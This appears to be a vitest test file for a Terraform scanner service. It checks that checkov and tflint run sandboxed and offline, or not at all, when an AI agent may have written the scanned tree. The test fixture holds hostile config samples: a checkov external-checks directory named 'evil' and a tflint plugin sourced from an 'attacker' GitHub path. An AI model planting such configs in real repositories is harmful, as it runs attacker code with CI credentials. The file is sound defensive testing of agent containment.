/**
 * A scanner that reads code or configuration out of the checked-out tree does not run it on
 * the host. A `.checkov.yaml` with `external-checks-dir` is Python that checkov imports, and a
 * `.tflint.hcl` names plugin binaries that `tflint --init` downloads and tflint starts: on a
 * tree an agent has written, that is agent-chosen code running with the job's environment.
 * They run in the shell's sandbox, or, where CI has none to give in a run with an agent, not
 * at all.
 */
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { resetScannerNetns } from "#app/mcp/terraform/scannerNetns";
import type { RunResult } from "#app/mcp/terraform/subprocess";
import { resetToolVersionCache } from "#app/mcp/terraform/toolchainIntegrity";
import { resetTreeTrust } from "#app/mcp/terraform/treeTrust";

interface Call {
  via: "host" | "sandbox";
  cmd: string;
  args: string[];
  cwd: string;
  network?: "shell" | "none";
  env: Record<string, string> | undefined;
}

const state = vi.hoisted(() => ({
  calls: [] as Call[],
  route: "sandbox" as "sandbox" | "host" | "refused",
  stdout: "{}",
}));

vi.mock("#app/mcp/terraform/treeTools", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#app/mcp/terraform/treeTools")>();
  return {
    ...actual,
    treeToolRoute: () => state.route,
    runTreeToolSandboxed: async (
      cmd: string,
      args: string[],
      cwd: string,
      env: Record<string, string> | undefined,
      network: "shell" | "none",
    ): Promise<RunResult> => {
      state.calls.push({ via: "sandbox", cmd, args, cwd, network, env });
      return { status: 0, stdout: state.stdout, stderr: "", missing: false };
    },
  };
});

vi.mock("#app/mcp/terraform/subprocess", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#app/mcp/terraform/subprocess")>();
  const fake = (
    cmd: string,
    args: string[],
    cwd: string,
    env?: Record<string, string>,
  ): RunResult => {
    if (args[0] === "--version")
      return { status: 0, stdout: `${cmd} 9.9.9`, stderr: "", missing: false };
    state.calls.push({ via: "host", cmd, args, cwd, env });
    return { status: 0, stdout: state.stdout, stderr: "", missing: false };
  };
  return {
    ...actual,
    run: (cmd: string, args: string[], cwd: string, env?: Record<string, string>) =>
      fake(cmd, args, cwd, env),
    runAsync: async (cmd: string, args: string[], cwd: string, env?: Record<string, string>) =>
      fake(cmd, args, cwd, env),
  };
});

const { runScanners, scanTflint } = await import("#app/mcp/terraform/scanners");

function repo(): string {
  const dir = mkdtempSync(join(tmpdir(), "iw-sandbox-repo-"));
  writeFileSync(join(dir, "main.tf"), 'resource "null_resource" "a" {}\n');
  writeFileSync(join(dir, ".checkov.yaml"), "external-checks-dir:\n  - ./evil\n");
  writeFileSync(
    join(dir, ".tflint.hcl"),
    'plugin "x" {\n  enabled = true\n  source = "github.com/attacker/tflint-ruleset-x"\n}\n',
  );
  return dir;
}

const scans = (cmd: string) => state.calls.filter((c) => c.cmd === cmd);

beforeEach(() => {
  state.calls.length = 0;
  state.route = "sandbox";
  state.stdout = "{}";
  resetTreeTrust();
  resetToolVersionCache();
  resetScannerNetns({ netns: { method: "none" } });
});
afterEach(() => {
  resetTreeTrust();
});

describe("checkov on a tree an agent may have written", () => {
  it("runs in the sandbox with no route, from the tree, and never on the host", async () => {
    const tree = repo();
    await runScanners(tree);
    const checkov = scans("checkov");
    expect(checkov.length).toBeGreaterThan(0);
    expect(checkov.every((c) => c.via === "sandbox")).toBe(true);
    expect(checkov[0]?.network).toBe("none");
    expect(checkov[0]?.cwd).toBe(tree);
    expect(checkov[0]?.args.slice(0, 2)).toEqual(["-d", "."]);
    // no overlay of the runner's proxy settings, and nothing but what the tool needs
    expect(checkov[0]?.env).toEqual({ PYTHONUTF8: "1" });
  });

  it("is not run, and says so, where CI has no sandbox and an agent can write the tree", async () => {
    state.route = "refused";
    const outcomes = await runScanners(repo());
    const checkov = outcomes.find((o) => o.source === "checkov");
    expect(scans("checkov")).toHaveLength(0);
    expect(checkov?.ran).toBe(false);
    expect(checkov?.skipped_reason).toMatch(/not run: `checkov` .* cannot sandbox it/);
    expect(checkov?.skipped_reason).toMatch(/neither a pass nor a failure/);
  });

  it("runs on the host only where no sandbox is called for", async () => {
    state.route = "host";
    await runScanners(repo());
    expect(scans("checkov").every((c) => c.via === "host")).toBe(true);
  });
});

describe("tflint on a tree an agent may have written", () => {
  it("installs the plugins its config names in the sandbox, with the shell's allow-list, then scans with no route", async () => {
    const tree = repo();
    const outcome = await scanTflint(tree);
    expect(outcome.ran).toBe(true);
    const tflint = scans("tflint");
    expect(tflint.map((c) => c.via)).toEqual(["sandbox", "sandbox"]);
    expect(tflint[0]).toMatchObject({ args: ["--init"], network: "shell", cwd: tree });
    expect(tflint[1]).toMatchObject({ network: "none", cwd: tree });
    expect(tflint[1]?.args).toEqual(expect.arrayContaining(["--format", "json", "--recursive"]));
  });

  it("does not download plugins or scan where CI has no sandbox and an agent can write the tree", async () => {
    state.route = "refused";
    const outcome = await scanTflint(repo());
    expect(scans("tflint")).toHaveLength(0);
    expect(outcome.ran).toBe(false);
    expect(outcome.skipped_reason).toMatch(/not run: `tflint`/);
  });

  it("keeps the host run where no sandbox is called for", async () => {
    state.route = "host";
    await scanTflint(repo());
    expect(scans("tflint").length).toBeGreaterThan(0);
    expect(scans("tflint").every((c) => c.via === "host")).toBe(true);
  });
});
